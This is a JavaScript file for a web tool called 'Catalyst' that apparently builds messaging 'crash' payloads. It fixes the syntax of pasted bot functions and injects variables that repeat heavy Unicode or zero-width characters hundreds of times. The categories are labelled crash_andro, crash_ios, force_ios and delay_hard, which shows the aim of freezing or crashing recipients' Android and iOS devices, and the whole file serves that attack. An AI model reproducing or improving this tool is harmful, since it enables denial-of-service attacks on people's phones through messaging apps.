// === FIXED CATALYST - APP.JS (PRODUCTION READY) ===
const inputEl = document.getElementById('inputPayload');
const outputEl = document.getElementById('outputPayload');
const statusText = document.getElementById('statusText');

function autoFixSyntax(code) {
    if (!code || !code.trim()) return "";
    
    let fixed = code.trim();
    fixed = fixed.replace(/,\s*([\]}])/g, '$1');
    fixed = fixed.replace(/([{,]\s*)([a-zA-Z_$][a-zA-Z0-9_$]*)\s*:/g, '$1"$2":');
    
    let braceDiff = (fixed.match(/\{/g) || []).length - (fixed.match(/\}/g) || []).length;
    if (braceDiff > 0) fixed += '\n' + '}'.repeat(braceDiff);
    
    let bracketDiff = (fixed.match(/\[/g) || []).length - (fixed.match(/\]/g) || []).length;
    if (bracketDiff > 0) fixed += '\n' + ']'.repeat(bracketDiff);
    
    let parenDiff = (fixed.match(/\(/g) || []).length - (fixed.match(/\)/g) || []).length;
    if (parenDiff > 0) fixed += ')'.repeat(parenDiff);
    
    fixed = fixed.replace(/(async\s+)?function\s+\w+\s*\(\s*[^,)]+/, (match) => {
        return match.replace(/\(\s*[^,)]+/, '(sock');
    });
    
    return fixed;
}

function fixPayload() {
    const raw = inputEl?.value?.trim();
    if (!raw) {
        updateStatus("⚠️ Paste payload dulu!", "text-red-400");
        return;
    }
    
    const fixed = autoFixSyntax(raw);
    if (outputEl) outputEl.value = fixed;
    updateStatus("✅ Syntax Fixed!", "text-green-400");
}

function setCustomChar(char) {
    const customInput = document.getElementById('customChar');
    if (customInput) {
        customInput.value = char;
        updateStatus(`📋 ${char} selected`, "text-yellow-400");
    }
}

function injectPayload() {
    const categoryEl = document.getElementById('payloadCategory');
    const baseTextEl = document.getElementById('baseText');
    const customCharEl = document.getElementById('customChar');
    const loopCountEl = document.getElementById('loopCount');
    
    if (!categoryEl || !loopCountEl) {
        updateStatus("❌ Config error", "text-red-400");
        return;
    }
    
    const category = categoryEl.value.trim();
    const baseText = baseTextEl?.value?.trim() || "Auto";
    const customChar = customCharEl?.value || "";
    const loopCount = parseInt(loopCountEl.value) || 500;
    const currentOutput = outputEl?.value?.trim();
    
    if (!currentOutput) {
        updateStatus("⚠️ Fix payload dulu!", "text-orange-400");
        return;
    }
    
    const charMap = {
        "blank_andro": " \n\t\r",
        "crash_andro": "ꦾ",
        "delay_hard": "퟿",
        "bulldozer": "\\u200B\\u200C\\u200D\\uFEFF",
        "force_ios": "ြ",
        "crash_ios": "﷽"
    };
    
    const prefixMap = {
        "blank_andro": "var_blank_",
        "crash_andro": "var_crash_",
        "delay_hard": "var_delay_",
        "bulldozer": "var_buldo_",
        "force_ios": "var_fc_",
        "crash_ios": "var_ios_"
    };
    
    let heavyChar = charMap[category] || " ";
    let varPrefix = prefixMap[category] || "var_";
    let isCustom = false;
    
    if (customChar && customChar.trim() !== "") {
        heavyChar = customChar;
        varPrefix = "var_custom_";
        isCustom = true;
    }
    
    const varName = varPrefix + Math.floor(Math.random() * 9000 + 1000);
    const categoryLabel = isCustom ? "CUSTOM" : category.toUpperCase().replace("_", " ");
    
    const injectCode = `\n  // [CATALYST:${categoryLabel}]\n  const ${varName} = "${baseText}" + "${heavyChar}".repeat(${loopCount});`;
    
    const firstBrace = currentOutput.indexOf('{');
    let finalOutput;
    
    if (firstBrace !== -1) {
        finalOutput = currentOutput.slice(0, firstBrace + 1) + injectCode + '\n' + currentOutput.slice(firstBrace + 1);
    } else {
        finalOutput = injectCode + '\n\n' + currentOutput;
    }
    
    if (outputEl) outputEl.value = finalOutput;
    updateStatus(`🚀 [${categoryLabel}] Injected!`, "text-purple-400");
}

function copyResult() {
    const text = outputEl?.value;
    if (!text) {
        updateStatus("⚠️ Nothing to copy", "text-orange-400");
        return;
    }
    
    if (navigator.clipboard?.writeText) {
        navigator.clipboard.writeText(text).then(() => {
            updateStatus("📋 Copied!", "text-blue-400");
            setTimeout(() => updateStatus("Ready.", "text-gray-400"), 1500);
        });
    } else {
        outputEl.select();
        document.execCommand('copy');
        updateStatus("📋 Copied!", "text-blue-400");
        setTimeout(() => updateStatus("Ready.", "text-gray-400"), 1500);
    }
}

function clearInput() {
    if (inputEl) inputEl.value = '';
    if (outputEl) outputEl.value = '';
    updateStatus("🗑️ Cleared", "text-gray-400");
}

function updateStatus(msg, colorClass) {
    if (!statusText) return;
    statusText.textContent = msg;
    statusText.className = `text-xs font-mono ${colorClass || 'text-gray-400'}`;
}

document.addEventListener('DOMContentLoaded', () => {
    const btnFix = document.getElementById('btnFix');
    const btnInject = document.getElementById('btnInject');
    const btnCopy = document.getElementById('btnCopy');
    const btnClear = document.getElementById('btnClear');
    
    if (btnFix) btnFix.onclick = fixPayload;
    if (btnInject) btnInject.onclick = injectPayload;
    if (btnCopy) btnCopy.onclick = copyResult;
    if (btnClear) btnClear.onclick = clearInput;
    
    document.addEventListener('keydown', (e) => {
        if (e.ctrlKey && e.key === 'Enter') {
            e.preventDefault();
            fixPayload();
        }
        if (e.ctrlKey && e.shiftKey && e.key === 'Enter') {
            e.preventDefault();
            injectPayload();
        }
    });
    
    updateStatus("🟢 Ready. Paste payload to start.", "text-green-400");
});